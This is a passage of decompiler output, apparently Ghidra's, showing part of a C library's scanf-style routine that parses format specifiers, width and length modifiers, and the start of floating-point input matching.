                *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
                uVar47 = (uint)*pbVar43;
                pauVar56 = pauVar23;
                while( true ) {
                  pauVar57 = local_698;
                  pauVar58 = local_6a0;
                  if ((byte)(*pauVar56)[0] != uVar47) {
                    local_698 = pauVar46;
                    FUN_0042f3ec(pauVar46,uVar47 & 0xff);
                    pauVar46 = local_698;
                    goto switchD_0042044c_default;
                  }
                  pauVar23 = (undefined1 (*) [16])((long)*pauVar56 + 1);
                  if (pauVar23 == pauVar41) {
                    pauVar59 = (undefined1 (*) [16])
                               (((long)pauVar56 - (long)pauVar27) + (long)pauVar59);
                    goto LAB_00420220;
                  }
                  pbVar43 = *(undefined **)((long)*pauVar46 + 8);
                  if (pbVar43 < *(byte **)pauVar46[1]) break;
LAB_004204ec:
                  uVar47 = FUN_0042e8ac(pauVar46);
                  pauVar56 = pauVar23;
                  if (uVar47 == 0xffffffff) goto LAB_00420514;
                }
              } while( true );
            }
LAB_004214c0:
            *(int *)local_6b0[5] = local_6d4;
            goto LAB_00420514;
          }
LAB_004201c8:
          pauVar41 = (undefined1 (*) [16])((long)*pauVar27 + 1);
          bVar37 = (*pauVar27)[0];
          if (bVar37 == 0x25) {
            bVar37 = *(byte *)((long)*pauVar27 + 1);
            local_4a0 = local_490;
            uVar14 = bVar37 - 0x30;
            local_498 = (undefined1 (*) [16])((long)*local_490 + local_488);
            pauVar58 = local_6a0;
            pauVar57 = local_698;
            if (uVar14 < 10) {
              bVar37 = *(byte *)((long)*pauVar27 + 2);
              uVar60 = (uint)bVar37;
              pauVar27 = (undefined1 (*) [16])((long)*pauVar27 + 2);
              uVar17 = bVar37 - 0x30;
              if (uVar17 < 10) {
                while (pauVar41 = pauVar27, (int)(uVar14 * 10) <= (int)(0x7fffffff - uVar17)) {
                  bVar37 = *(byte *)((long)*pauVar41 + 1);
                  uVar60 = (uint)bVar37;
                  uVar14 = uVar17 + uVar14 * 10;
                  pauVar56 = (undefined1 (*) [16])((long)*pauVar41 + 1);
                  uVar17 = bVar37 - 0x30;
                  pauVar27 = pauVar56;
                  if (9 < uVar17) goto joined_r0x00420f2c;
                  if (0xccccccc < (int)uVar14) {
                    bVar37 = *(byte *)((long)*pauVar41 + 2);
                    pauVar35 = (undefined1 (*) [16])((long)*pauVar41 + 2);
                    goto joined_r0x00420354;
                  }
                }
                pauVar35 = (undefined1 (*) [16])((long)*pauVar41 + 1);
                uVar60 = (uint)*(byte *)((long)*pauVar41 + 1);
                if (uVar60 - 0x30 < 10) {
                  do {
                    pauVar56 = (undefined1 (*) [16])((long)*pauVar35 + 1);
                    uVar60 = (uint)*(byte *)((long)*pauVar35 + 1);
                    if (9 < uVar60 - 0x30) {
                      uVar14 = 0xffffffff;
                      pauVar27 = pauVar56;
                      pauVar41 = pauVar35;
                      goto joined_r0x00420f2c;
                    }
                    pauVar35 = (undefined1 (*) [16])((long)*pauVar35 + 2);
                    bVar37 = (*pauVar35)[0];
joined_r0x00420354:
                  } while (bVar37 - 0x30 < 10);
                  uVar60 = (uint)bVar37;
                  uVar14 = 0xffffffff;
                  pauVar27 = pauVar35;
                  pauVar41 = pauVar56;
                }
                else {
                  uVar14 = 0xffffffff;
                  pauVar27 = pauVar35;
                }
              }
joined_r0x00420f2c:
              if (uVar60 == 0x24) {
                bVar37 = *(byte *)((long)*pauVar41 + 2);
                pauVar41 = (undefined1 (*) [16])((long)*pauVar41 + 2);
                local_6f8 = (undefined1 (*) [16])CONCAT44(local_6f8._4_4_,uVar14);
                goto LAB_004205dc;
              }
              uVar60 = (uint)(byte)(*pauVar27)[0];
              local_6c0 = (undefined1 (*) [16])((ulong)local_6c0._4_4_ << 0x20);
              local_6f8 = (undefined1 (*) [16])((ulong)local_6f8 & 0xffffffff00000000);
LAB_004203a8:
              if (uVar14 == 0) {
                uVar14 = 0xffffffff;
              }
            }
            else {
              local_6f8 = (undefined1 (*) [16])((ulong)local_6f8._4_4_ << 0x20);
LAB_004205dc:
              pauVar27 = pauVar41;
              uVar17 = 0;
              while( true ) {
                uVar60 = (uint)bVar37;
                uVar14 = uVar60 - 0x27 & 0xff;
                if (0x22 < uVar14) break;
                pauVar41 = (undefined1 (*) [16])((long)*pauVar27 + 1);
                if ((0x400000009U >> ((ulong)uVar14 & 0x3f) & 1) == 0) {
                  uVar14 = uVar60 - 0x30;
                  local_6c0 = (undefined1 (*) [16])CONCAT44(local_6c0._4_4_,uVar17);
                  if (9 < uVar14) {
                    uVar14 = 0xffffffff;
                    goto LAB_00420404;
                  }
                  uVar60 = (uint)*(byte *)((long)*pauVar27 + 1);
                  uVar17 = uVar60 - 0x30;
                  pauVar27 = pauVar41;
                  if (9 < uVar17) goto LAB_004203a8;
                  goto LAB_0042073c;
                }
                if (uVar60 == 0x2a) {
                  uVar14 = uVar17 | 8;
                }
                else if (uVar60 == 0x49) {
                  uVar14 = uVar17 | 0x400;
                }
                else {
                  uVar14 = uVar17;
                  if ((uVar60 == 0x27) &&
                     (uVar14 = uVar17 | 0x80, local_6e0 == (undefined1 (*) [16])0x0)) {
                    uVar14 = uVar17;
                  }
                }
                bVar37 = (*pauVar41)[0];
                pauVar27 = pauVar41;
                uVar17 = uVar14;
              }
              uVar14 = 0xffffffff;
              local_6c0 = (undefined1 (*) [16])CONCAT44(local_6c0._4_4_,uVar17);
            }
            goto LAB_004203b0;
          }
          if ((*(ushort *)(*(undefined **)((long)pauVar53[6] + 8) + (ulong)bVar37 * 2) >> 0xd & 1)
              != 0) {
            uVar15 = 1;
            pauVar59 = pauVar23;
            goto LAB_00420220;
          }
          if (uVar47 == 0xffffffff) goto LAB_004214c0;
          pbVar43 = *(undefined **)((long)*pauVar46 + 8);
          if (pbVar43 < *(byte **)pauVar46[1]) {
            *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
            uVar47 = (uint)*pbVar43;
          }
          else {
            local_6c0 = pauVar53;
            uVar47 = FUN_0042e8ac(pauVar46);
            pauVar53 = local_6c0;
            if (uVar47 == 0xffffffff) goto LAB_00420514;
          }
          if (uVar15 != 0) {
            pauVar23 = *(undefined1 (**) [16])((long)pauVar53[6] + 8);
            uVar2 = *(ushort *)(*pauVar23 + (long)(int)uVar47 * 2);
            while ((uVar2 >> 0xd & 1) != 0) {
              pbVar43 = *(undefined **)((long)*pauVar46 + 8);
              if (pbVar43 < *(byte **)pauVar46[1]) {
                *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
                uVar47 = (uint)*pbVar43;
              }
              else {
                uVar47 = FUN_0042e8ac(pauVar46);
                if (uVar47 == 0xffffffff) goto LAB_004209c8;
                pauVar23 = *(undefined1 (**) [16])((long)pauVar53[6] + 8);
              }
              pauVar59 = (undefined1 (*) [16])((long)*pauVar59 + 1);
              uVar2 = *(ushort *)(*pauVar23 + (long)(int)uVar47 * 2);
            }
          }
          pauVar57 = local_698;
          pauVar58 = local_6a0;
          if (bVar37 != uVar47) {
            local_698 = pauVar46;
            FUN_0042f3ec(pauVar46,uVar47 & 0xff);
            pauVar46 = local_698;
            goto switchD_0042044c_default;
          }
          uVar15 = 0;
          goto LAB_00420220;
        }
        local_6a8 = (undefined1 (*) [16])((ulong)local_6a8._4_4_ << 0x20);
        local_6d0 = (undefined1 (*) [16])0x0;
        local_718 = (ulong *)0x0;
        pauVar58 = (undefined1 (*) [16])local_480;
        pauVar57 = (undefined1 (*) [16])&local_660;
        goto switchD_0042044c_default;
      }
      *(undefined4 *)pauVar53[5] = 0x16;
    }
    else {
      *(undefined4 *)pauVar53[5] = 9;
    }
  }
  else if (*(int *)param_1[0xc] == -1) goto LAB_004200a4;
  goto LAB_0042052c;
  while( true ) {
    uVar60 = (uint)*(byte *)((long)*pauVar56 + 1);
    uVar14 = uVar17 + uVar14 * 10;
    pauVar27 = (undefined1 (*) [16])((long)*pauVar56 + 1);
    uVar17 = uVar60 - 0x30;
    if (9 < uVar17) goto LAB_004203a8;
    pauVar41 = pauVar27;
    if (0xccccccc < (int)uVar14) break;
LAB_0042073c:
    pauVar56 = pauVar41;
    if ((int)((0x7fffffff - uVar17) + uVar14 * -10) < 0 != SBORROW4(0x7fffffff - uVar17,uVar14 * 10)
       ) {
      bVar37 = *(byte *)((long)*pauVar56 + 1);
      pauVar41 = (undefined1 (*) [16])((long)*pauVar56 + 1);
      goto joined_r0x00420e8c;
    }
  }
  bVar37 = *(byte *)((long)*pauVar56 + 2);
  pauVar41 = (undefined1 (*) [16])((long)*pauVar56 + 2);
joined_r0x00420e8c:
  do {
    uVar60 = (uint)bVar37;
    pauVar27 = pauVar41;
    if (9 < uVar60 - 0x30) break;
    uVar60 = (uint)*(byte *)((long)*pauVar41 + 1);
    pauVar27 = (undefined1 (*) [16])((long)*pauVar41 + 1);
    if (9 < uVar60 - 0x30) break;
    pauVar41 = (undefined1 (*) [16])((long)*pauVar41 + 2);
    bVar37 = (*pauVar41)[0];
  } while( true );
  uVar14 = 0xffffffff;
LAB_004203b0:
  pauVar41 = (undefined1 (*) [16])((long)*pauVar27 + 1);
  if (uVar60 == 0x6d) {
    uVar60 = (uint)*(byte *)((long)*pauVar27 + 1);
    if (uVar60 == 0x6c) {
      uVar60 = (uint)*(byte *)((long)*pauVar27 + 2);
      pauVar27 = (undefined1 (*) [16])((long)*pauVar27 + 2);
      local_6c0 = (undefined1 (*) [16])((ulong)local_6c0 | 0x2001);
    }
    else {
      local_6c0 = (undefined1 (*) [16])((ulong)local_6c0 | 0x2000);
      pauVar27 = pauVar41;
    }
    goto LAB_00420400;
  }
  if (0x6d < uVar60) {
    if (uVar60 == 0x77) {
      uVar17 = (uint)*(byte *)((long)*pauVar27 + 1);
      if (uVar17 == 0x66) {
        uVar17 = *(byte *)((long)*pauVar27 + 2) - 0x30;
        if (9 < uVar17) goto LAB_004210c4;
        pauVar41 = (undefined1 (*) [16])((long)*pauVar27 + 3);
        bVar13 = true;
        uVar44 = *(byte *)((long)*pauVar27 + 3) - 0x30;
        if (uVar44 < 10) goto LAB_00421180;
joined_r0x00427950:
        if (uVar17 != 8) goto LAB_004210c4;
      }
      else {
        uVar17 = uVar17 - 0x30;
        if (9 < uVar17) goto LAB_004210c4;
        pauVar41 = (undefined1 (*) [16])((long)*pauVar27 + 2);
        bVar13 = false;
        uVar44 = *(byte *)((long)*pauVar27 + 2) - 0x30;
        if (9 < uVar44) goto joined_r0x00427950;
LAB_00421180:
        while( true ) {
          pauVar27 = pauVar41;
          pauVar41 = (undefined1 (*) [16])((long)*pauVar27 + 1);
          if ((int)((0x7fffffff - uVar44) + uVar17 * -10) < 0 !=
              SBORROW4(0x7fffffff - uVar44,uVar17 * 10)) {
            if (9 < (byte)(*pauVar41)[0] - 0x30) goto LAB_004210c4;
            pbVar43 = (byte *)((long)*pauVar27 + 2);
            goto LAB_004211e4;
          }
          uVar60 = (uint)(byte)(*pauVar41)[0];
          uVar17 = uVar44 + uVar17 * 10;
          uVar44 = uVar60 - 0x30;
          if (9 < uVar44) break;
          if (0xccccccc < (int)uVar17) {
            if (9 < *(byte *)((long)*pauVar27 + 2) - 0x30) goto LAB_004210c4;
            pbVar43 = (byte *)((long)*pauVar27 + 3);
            goto LAB_004211e4;
          }
        }
        pauVar27 = pauVar41;
        if (bVar13) {
          if (uVar17 != 0x10) {
            if ((int)uVar17 < 0x11) goto joined_r0x00427950;
            if ((uVar17 - 0x20 & 0xffffffdf) != 0) {
              if ((int)uVar17 < 0x21) goto LAB_004210c4;
              goto LAB_00425d80;
            }
          }
LAB_00425d88:
          uVar60 = (uint)(byte)(*pauVar41)[0];
          local_6c0 = (undefined1 (*) [16])((ulong)local_6c0 | 3);
          goto LAB_00420400;
        }
        if (uVar17 == 0x20) goto LAB_00420400;
        if (0x20 < (int)uVar17) {
LAB_00425d80:
          if (uVar17 != 0x40) goto LAB_004210c4;
          goto LAB_00425d88;
        }
        if (uVar17 != 8) {
          if (uVar17 != 0x10) goto LAB_004210c4;
          goto LAB_00421078;
        }
      }
      uVar60 = (uint)(byte)(*pauVar41)[0];
      local_6c0 = (undefined1 (*) [16])((ulong)local_6c0 | 0x200);
      pauVar27 = pauVar41;
LAB_00420400:
      if (uVar60 == 0) goto switchD_0042044c_default;
    }
    else {
      if (0x77 < uVar60) {
        if (uVar60 != 0x7a) goto LAB_004208f0;
LAB_00420698:
        uVar60 = (uint)*(byte *)((long)*pauVar27 + 1);
        local_6c0 = (undefined1 (*) [16])((ulong)local_6c0 | 1);
        pauVar27 = pauVar41;
        goto LAB_00420400;
      }
      if (uVar60 == 0x71) goto LAB_00421050;
      if (uVar60 == 0x74) goto LAB_00420698;
    }
LAB_00420404:
    pauVar41 = (undefined1 (*) [16])((long)*pauVar27 + 1);
    if (uVar15 != 0) goto LAB_004208f0;
    uVar17 = uVar60 - 0x43;
    uVar15 = uVar17 & 0xff;
    if (0x2b < uVar15) goto LAB_004208f0;
LAB_0042041c:
    if ((-0x80101000002 >> ((ulong)uVar15 & 0x3f) & 1U) != 0) goto LAB_004208f0;
    switch(uVar17) {
    case 0:
      goto code_r0x00420be8;
    case 1:
    case 5:
    case 6:
    case 7:
    case 8:
    case 9:
    case 10:
    case 0xb:
    case 0xc:
    case 0xd:
    case 0xe:
    case 0xf:
    case 0x11:
    case 0x12:
    case 0x13:
    case 0x14:
    case 0x16:
    case 0x17:
    case 0x19:
    case 0x1a:
    case 0x1b:
    case 0x1c:
    case 0x1d:
    case 0x25:
    case 0x27:
    case 0x28:
    case 0x29:
    case 0x2a:
      goto switchD_0042044c_default;
    case 2:
    case 3:
    case 4:
    case 0x1e:
    case 0x22:
    case 0x23:
    case 0x24:
      if (uVar47 == 0xffffffff) goto LAB_0042152c;
      goto code_r0x004212b8;
    case 0x10:
      if (((uint)local_6c0 >> 3 & 1) == 0) goto LAB_00420a08;
      uVar21 = 8;
      goto LAB_00420af4;
    case 0x15:
      uVar15 = 0x10;
      break;
    case 0x18:
      goto code_r0x00421b40;
    case 0x1f:
      uVar15 = 2;
      break;
    case 0x20:
      goto code_r0x00421930;
    case 0x21:
      uVar15 = 10;
      local_6c0 = (undefined1 (*) [16])((ulong)local_6c0 | 0x40);
      break;
    case 0x26:
      uVar15 = 0;
      local_6c0 = (undefined1 (*) [16])((ulong)local_6c0 | 0x40);
      break;
    case 0x2b:
      goto code_r0x004218c8;
    default:
      goto switchD_0042044c_default;
    }
    if (uVar47 == 0xffffffff) goto LAB_0042152c;
    goto LAB_0042155c;
  }
  if (uVar60 == 0x68) {
    uVar60 = (uint)*(byte *)((long)*pauVar27 + 1);
    if (uVar60 == 0x68) {
      uVar60 = (uint)*(byte *)((long)*pauVar27 + 2);
      local_6c0 = (undefined1 (*) [16])((ulong)local_6c0 | 0x200);
      pauVar27 = (undefined1 (*) [16])((long)*pauVar27 + 2);
      goto LAB_00420400;
    }
LAB_00421078:
    local_6c0 = (undefined1 (*) [16])((ulong)local_6c0 | 4);
    pauVar27 = pauVar41;
    goto LAB_00420400;
  }
  if (0x68 < uVar60) {
    if (uVar60 == 0x6a) goto LAB_00420698;
    if (uVar60 == 0x6c) {
      uVar60 = (uint)*(byte *)((long)*pauVar27 + 1);
      if (uVar60 == 0x6c) {
        uVar60 = (uint)*(byte *)((long)*pauVar27 + 2);
        local_6c0 = (undefined1 (*) [16])((ulong)local_6c0 | 3);
        pauVar27 = (undefined1 (*) [16])((long)*pauVar27 + 2);
      }
      else {
        local_6c0 = (undefined1 (*) [16])((ulong)local_6c0 | 1);
        pauVar27 = pauVar41;
      }
      goto LAB_00420400;
    }
    if (uVar15 != 0) goto LAB_004208f0;
    uVar17 = uVar60 - 0x43;
    uVar15 = uVar17 & 0xff;
    goto LAB_0042041c;
  }
  if (uVar60 == 0x4c) {
LAB_00421050:
    uVar60 = (uint)*(byte *)((long)*pauVar27 + 1);
    local_6c0 = (undefined1 (*) [16])((ulong)local_6c0 | 3);
    pauVar27 = pauVar41;
    goto LAB_00420400;
  }
  if (uVar60 != 0x61) goto LAB_00420400;
  bVar37 = *(byte *)((long)*pauVar27 + 1);
  if (((bVar37 & 0xf7) == 0x53 || bVar37 == 0x73) && ((local_758 >> 1 & 1) == 0)) {
    uVar60 = (uint)bVar37;
    local_6c0 = (undefined1 (*) [16])((ulong)local_6c0 | 0x100);
    pauVar27 = pauVar41;
    goto LAB_00420404;
  }
LAB_004208f0:
  uVar18 = *(undefined4 *)local_6b0[5];
  *(undefined4 *)local_6b0[5] = 0;
  pauVar59 = pauVar23;
  if (uVar47 == 0xffffffff) goto LAB_004209b4;
  do {
    pauVar23 = pauVar59;
    pbVar43 = *(undefined **)((long)*pauVar46 + 8);
    if (pbVar43 < *(byte **)pauVar46[1]) {
      *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
      uVar15 = (uint)*pbVar43;
    }
    else {
      uVar15 = FUN_0042e8ac(pauVar46);
      if (uVar15 == 0xffffffff) {
        iVar16 = *(int *)local_6b0[5];
        local_6d4 = iVar16;
        goto LAB_004209c0;
      }
    }
    pauVar59 = (undefined1 (*) [16])((long)*pauVar23 + 1);
  } while ((*(ushort *)(*(undefined **)((long)pauVar53[6] + 8) + (long)(int)uVar15 * 2) >> 0xd & 1)
           != 0);
  local_720 = (undefined1 (*) [16])CONCAT44(local_720._4_4_,uVar14);
  *(undefined4 *)local_6b0[5] = uVar18;
  local_700 = (undefined1 (*) [16])0x50;
  local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar15);
  local_740 = pauVar53;
  local_728 = pauVar27;
  FUN_0042f3ec(pauVar46,uVar15 & 0xff);
  pauVar27 = local_728;
  pauVar53 = local_740;
  pauVar58 = local_6a0;
  pauVar57 = local_698;
  uVar47 = (uint)local_6f0;
  uVar14 = (uint)local_720;
  switch(uVar60) {
  case 0x25:
    pbVar43 = *(undefined **)((long)*pauVar46 + 8);
    if (pbVar43 < *(byte **)pauVar46[1]) {
      *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
      uVar14 = (uint)*pbVar43;
    }
    else {
      local_6c0 = local_740;
      uVar14 = FUN_0042e8ac(pauVar46);
      pauVar53 = local_6c0;
      if (uVar14 == 0xffffffff) goto LAB_00420514;
    }
    pauVar57 = local_698;
    pauVar58 = local_6a0;
    if (uVar14 != 0x25) {
      local_698 = pauVar46;
      FUN_0042f3ec(pauVar46,uVar14 & 0xff);
      pauVar46 = local_698;
      goto switchD_0042044c_default;
    }
    uVar15 = 0;
    uVar47 = 0x25;
    goto LAB_00420220;
  case 0x26:
  case 0x27:
  case 0x28:
  case 0x29:
  case 0x2a:
  case 0x2b:
  case 0x2c:
  case 0x2d:
  case 0x2e:
  case 0x2f:
  case 0x30:
  case 0x31:
  case 0x32:
  case 0x33:
  case 0x34:
  case 0x35:
  case 0x36:
  case 0x37:
  case 0x38:
  case 0x39:
  case 0x3a:
  case 0x3b:
  case 0x3c:
  case 0x3d:
  case 0x3e:
  case 0x3f:
  case 0x40:
  case 0x42:
  case 0x44:
  case 0x48:
  case 0x49:
  case 0x4a:
  case 0x4b:
  case 0x4c:
  case 0x4d:
  case 0x4e:
  case 0x4f:
  case 0x50:
  case 0x51:
  case 0x52:
  case 0x54:
  case 0x55:
  case 0x56:
  case 0x57:
  case 0x59:
  case 0x5a:
  case 0x5c:
  case 0x5d:
  case 0x5e:
  case 0x5f:
  case 0x60:
  case 0x68:
  case 0x6a:
  case 0x6b:
  case 0x6c:
  case 0x6d:
  case 0x71:
  case 0x72:
  case 0x74:
  case 0x76:
  case 0x77:
    goto switchD_0042044c_default;
  case 0x41:
  case 0x45:
  case 0x46:
  case 0x47:
  case 0x61:
  case 0x65:
  case 0x66:
  case 0x67:
code_r0x004212b8:
    pbVar43 = *(undefined **)((long)*pauVar46 + 8);
    if (pbVar43 < *(byte **)pauVar46[1]) {
      *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
      uVar15 = (uint)*pbVar43;
LAB_004212d0:
      pauVar56 = local_490;
      pauVar27 = local_498;
      iVar16 = uVar14 - 1;
      if ((int)uVar14 < 1) {
        iVar16 = -1;
      }
      if ((uVar15 - 0x2b & 0xfffffffd) == 0) {
        if (local_498 == local_4a0) {
          if (local_498 != (undefined1 (*) [16])0x0) {
            local_6f0 = pauVar53;
            uVar21 = FUN_0043ba20();
            pauVar53 = local_6f0;
            if ((uVar21 & 1) == 0) {
              local_4a0 = (undefined1 (*) [16])0x0;
              local_498 = (undefined1 (*) [16])0x0;
            }
            else {
              local_498 = (undefined1 (*) [16])((long)*local_490 + local_488);
              local_4a0 = (undefined1 (*) [16])
                          ((long)local_490 + ((long)pauVar27 - (long)pauVar56) + 1);
              *(byte *)((long)local_490 + ((long)pauVar27 - (long)pauVar56)) = (byte)uVar15;
            }
          }
        }
        else {
          (*local_4a0)[0] = (byte)uVar15;
          local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
        }
        pauVar58 = local_6a0;
        pauVar57 = local_698;
        if (iVar16 == 0) goto switchD_0042044c_default;
        pbVar43 = *(undefined **)((long)*pauVar46 + 8);
        if (pbVar43 < *(byte **)pauVar46[1]) {
          *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
          uVar15 = (uint)*pbVar43;
          uVar14 = uVar15;
        }
        else {
          local_6f0 = pauVar53;
          uVar15 = FUN_0042e8ac(pauVar46);
          pauVar58 = local_6a0;
          pauVar57 = local_698;
          if (uVar15 == 0xffffffff) goto switchD_0042044c_default;
          uVar14 = uVar15 & 0xff;
          pauVar53 = local_6f0;
        }
        iVar19 = iVar16 + -1;
        pauVar59 = (undefined1 (*) [16])((long)*pauVar23 + 2);
        if (iVar16 < 1) {
          iVar19 = -1;
        }
        uVar18 = 1;
        iVar16 = iVar19;
      }
      else {
        uVar14 = uVar15 & 0xff;
        uVar18 = 0;
      }
      pauVar27 = local_490;
      pauVar23 = local_498;
      bVar37 = (byte)uVar15;
      if (*(int *)(*(undefined **)pauVar53[7] + (ulong)uVar14 * 4) == 0x6e) {
        if (local_498 == local_4a0) {
          if (local_498 != (undefined1 (*) [16])0x0) {
            local_6f0 = pauVar53;
            uVar21 = FUN_0043ba20();
            pauVar53 = local_6f0;
            if ((uVar21 & 1) == 0) {
              local_4a0 = (undefined1 (*) [16])0x0;
              local_498 = (undefined1 (*) [16])0x0;
            }
            else {
              local_498 = (undefined1 (*) [16])((long)*local_490 + local_488);
              local_4a0 = (undefined1 (*) [16])
                          ((long)local_490 + ((long)pauVar23 - (long)pauVar27) + 1);
              *(byte *)((long)local_490 + ((long)pauVar23 - (long)pauVar27)) = bVar37;
            }
          }
        }
        else {
          (*local_4a0)[0] = bVar37;
          local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
        }
        pauVar58 = local_6a0;
        pauVar57 = local_698;
        if (iVar16 == 0) goto switchD_0042044c_default;
        pbVar43 = *(undefined **)((long)*pauVar46 + 8);
        if (pbVar43 < *(byte **)pauVar46[1]) {
          *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
          uVar21 = (ulong)*pbVar43;
          uVar48 = uVar21;
        }
        else {
          local_6f0 = pauVar53;
          uVar21 = FUN_0042e8ac(pauVar46);
          pauVar58 = local_6a0;
          pauVar57 = local_698;
          if ((uint)uVar21 == 0xffffffff) goto switchD_0042044c_default;
          uVar48 = (ulong)((uint)uVar21 & 0xff);
          pauVar53 = local_6f0;
        }
        pauVar58 = local_6a0;
        pauVar57 = local_698;
        if (*(int *)(*(undefined **)pauVar53[7] + uVar48 * 4) != 0x61)
        goto switchD_0042044c_default;
        if (iVar16 < 1) {
          if (local_4a0 == local_498) {
            iVar16 = -1;
            local_6f0 = pauVar53;
            FUN_0041ff80(&local_4a0);
            pauVar53 = local_6f0;
          }
          else {
            iVar16 = -1;
            (*local_4a0)[0] = (byte)uVar21;
            local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
          }
        }
        else {
          iVar16 = iVar16 + -1;
          if (local_4a0 == local_498) {
            local_6f0 = pauVar53;
            FUN_0041ff80(&local_4a0);
            pauVar53 = local_6f0;
          }
          else {
            (*local_4a0)[0] = (byte)uVar21;
            local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
          }
          pauVar58 = local_6a0;
          pauVar57 = local_698;
          if (iVar16 == 0) goto switchD_0042044c_default;
        }
        pbVar43 = *(undefined **)((long)*pauVar46 + 8);
        if (pbVar43 < *(byte **)pauVar46[1]) {
          *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
          uVar48 = (ulong)*pbVar43;
          uVar21 = uVar48;
        }
        else {
          local_6f0 = pauVar53;
          uVar48 = FUN_0042e8ac(pauVar46);
          uVar21 = uVar48 & 0xffffffff;
          pauVar58 = local_6a0;
          pauVar57 = local_698;
          if ((uint)uVar48 == 0xffffffff) goto switchD_0042044c_default;
          uVar48 = (ulong)((uint)uVar48 & 0xff);
          pauVar53 = local_6f0;
        }
        uVar14 = (uint)uVar21;
        pauVar58 = local_6a0;
        pauVar57 = local_698;
        if (*(int *)(*(undefined **)pauVar53[7] + uVar48 * 4) != 0x6e)
        goto switchD_0042044c_default;
        if (0 < iVar16) {
          iVar16 = iVar16 + -1;
          if (local_4a0 == local_498) {
            local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar14);
            local_700 = pauVar53;
            FUN_0041ff80(&local_4a0,uVar21);
            uVar14 = (uint)local_6f0;
            pauVar53 = local_700;
          }
          else {
            (*local_4a0)[0] = (byte)uVar21;
            local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
          }
          if (iVar16 != 0) goto LAB_00424800;
LAB_00423cb0:
          pauVar59 = (undefined1 (*) [16])((long)*pauVar59 + 2);
          pauVar23 = local_4a0;
          goto LAB_004225b8;
        }
        if (local_4a0 == local_498) {
          iVar16 = -1;
          local_6f0 = pauVar53;
          FUN_0041ff80(&local_4a0,uVar21);
          pauVar53 = local_6f0;
        }
        else {
          iVar16 = -1;
          (*local_4a0)[0] = (byte)uVar21;
          local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
        }
LAB_00424800:
        pbVar43 = *(undefined **)((long)*pauVar46 + 8);
        if (pbVar43 < *(byte **)pauVar46[1]) {
          *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
          uVar14 = (uint)*pbVar43;
        }
        else {
          local_6f0 = pauVar53;
          uVar14 = FUN_0042e8ac(pauVar46);
          pauVar53 = local_6f0;
          if (uVar14 == 0xffffffff) goto LAB_0042858c;
        }
        if (uVar14 == 0x28) {
          iVar19 = iVar16 + -1;
          pauVar59 = (undefined1 (*) [16])((long)*pauVar59 + 3);
          if (iVar16 < 1) {
            iVar19 = -1;
          }
          if (local_4a0 == local_498) {
            local_6f0 = pauVar53;
            FUN_0041ff80(&local_4a0,0x28);
            pauVar53 = local_6f0;
          }
          else {
            (*local_4a0)[0] = 0x28;
            local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
          }
          do {
            pauVar58 = local_6a0;
            pauVar57 = local_698;
            if (iVar19 == 0) goto switchD_0042044c_default;
            pbVar43 = *(undefined **)((long)*pauVar46 + 8);
            if (pbVar43 < *(byte **)pauVar46[1]) {
              *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
              uVar14 = (uint)*pbVar43;
            }
            else {
              uVar14 = FUN_0042e8ac(pauVar46);
              pauVar58 = local_6a0;
              pauVar57 = local_698;
              if (uVar14 == 0xffffffff) goto switchD_0042044c_default;
            }
            if ((0x19 < (uVar14 & 0xffffffdf) - 0x41) &&
               ((pauVar58 = local_6a0, pauVar57 = local_698, 0x36 < uVar14 - 0x29 ||
                ((-0x4000000001ff82 >> ((ulong)(uVar14 - 0x29) & 0x3f) & 1U) != 0))))
            goto switchD_0042044c_default;
            pauVar59 = (undefined1 (*) [16])((long)*pauVar59 + 1);
            iVar19 = iVar19 - (uint)(0 < iVar19);
            if (local_4a0 == local_498) {
              FUN_0041ff80(&local_4a0,uVar14);
            }
            else {
              (*local_4a0)[0] = (byte)uVar14;
              local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
            }
          } while (uVar14 != 0x29);
          uVar14 = 0x29;
          pauVar23 = local_4a0;
          goto LAB_004225b8;
        }
        uVar21 = (ulong)(uVar14 & 0xff);
LAB_0042482c:
        local_700 = pauVar53;
        pauVar59 = (undefined1 (*) [16])((long)*pauVar59 + 2);
        local_6f0 = (undefined1 (*) [16])CONCAT44(local_6f0._4_4_,uVar14);
        FUN_0042f3ec(pauVar46,uVar21);
      }
      else {
        if (*(int *)(*(undefined **)pauVar53[7] + (ulong)uVar14 * 4) != 0x69) {
          if (uVar15 == 0x30 && iVar16 != 0) {
            if (local_498 == local_4a0) {
              local_6f0 = pauVar53;
              FUN_0041ff80(&local_4a0,0x30);
              pauVar53 = local_6f0;
            }
            else {
              (*local_4a0)[0] = 0x30;
              local_4a0 = (undefined1 (*) [16])((long)*local_4a0 + 1);
            }
            pbVar43 = *(undefined **)((long)*pauVar46 + 8);
            if (pbVar43 < *(byte **)pauVar46[1]) {
              *(byte **)((long)*pauVar46 + 8) = pbVar43 + 1;
              uVar15 = (uint)*pbVar43;
              uVar14 = uVar15;
LAB_004213a8:
              uVar21 = (ulong)uVar14;
              pauVar59 = (undefined1 (*) [16])((long)*pauVar59 + 1);
            }
            else {
              local_6f0 = pauVar53;
              uVar15 = FUN_0042e8ac(pauVar46);
              pauVar53 = local_6f0;
              if (uVar15 != 0xffffffff) {
                uVar14 = uVar15 & 0xff;
                goto LAB_004213a8;
              }
              local_6d4 = *(int *)local_6b0[5];
              uVar21 = 0xff;
            }
            if (iVar16 < 1) {
              if (*(int *)(*(undefined **)pauVar53[7] + uVar21 * 4) == 0x78) {
                iVar19 = -1;
                goto LAB_00424978;
              }
